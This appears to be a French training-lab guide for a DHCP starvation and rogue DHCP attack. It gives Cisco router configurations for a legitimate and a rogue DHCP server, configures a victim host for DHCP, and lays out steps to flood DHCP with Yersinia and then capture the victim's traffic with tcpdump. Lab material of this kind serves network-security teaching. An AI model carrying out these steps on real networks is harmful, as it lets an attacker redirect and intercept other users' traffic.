### Configuration du routeur RT-01

```shell
en
conf t
ip dhcp pool LAN_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.254
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.50
ip dhcp excluded-address 10.1.0.100 10.1.0.254

end
write memory
```
- Définir le pool DHCP de RT-01 de manière à laisser une plage libre pour l’utilisation ultérieure du serveur rogue.

***

### Configuration de base du serveur malveillant ROGUE-01

```shell
conf t
hostname ROGUE-01
ip domain-name formation.lab

int f0/0
 ip add 10.1.0.253 255.255.255.0
 no shut
 exit

ip route 0.0.0.0 0.0.0.0 10.1.0.254

ip dhcp pool ROGUE_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.100
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.100
ip dhcp excluded-address 10.1.0.151 10.1.0.255

end
write memory
```
- Préparer le router rogue avec son propre pool DHCP sur la même plage, mais en réservant une plage différente.

***

### Configuration réseau de l'hôte IT-01

```shell
#
# This is a sample network config, please uncomment lines to configure the network
#

# Uncomment this line to load custom interface files
# source /etc/network/interfaces.d/*

# Static config for eth0
#auto eth0
#iface eth0 inet static
#    address 10.1.0.1
#    netmask 255.255.255.0
#    gateway 10.1.0.254
#    up echo nameserver 1.1.1.1 >> /etc/resolv.conf

# DHCP config for eth0
auto eth0
iface eth0 inet dhcp
    hostname IT-01
```
- Configurer l'hôte pour qu'il utilise le DHCP.

***

### Déroulement de l’attaque

1. Démarrer les équipements R1, SW-01 et RED.
2. Lancer l’attaque DHCP flooding sur le segment RED avec Yersinia :
   - Exécuter :  
     ```shell
     yersinia -I
     ```
   - Sélectionner DHCP avec `F2` puis lancer l'attaque avec `X` et l'arretr avec `X` apres quelque seconde
3. Vérifier que toutes les adresses du pool de RT-01 ont été attribuées :
   - Sur RT-01 :  
     ```shell
     show ip dhcp binding
     ```
4. Démarrer le router rogue ROGUE-01.
5. Démarrer la machine IT-01.
6. Vérifier que l’adresse IP attribuée à IT-01 appartient à la plage 10.1.0.100-10.1.0.150 (celle du rogue).
   - Afficher l’IP de IT-01 :  
     ```shell
     ip addr show eth0
     ```
7. Lancer tcpdump sur RED, en vérifiant bien l’IP cible obtenue :
   - Exécuter :  
     ```shell
     tcpdump -i eth0 -n host <ip de IT-01> -v
     ```

***

### Remarques

- Adapter les plages d’exclusion pour éviter de chevaucher les pools.
- Vérifier l'obtention d’IP avant et après l’attaque en observant les plages utilisées.
- On peut compléter avec des captures Wireshark/GNS3 pour illustration.

***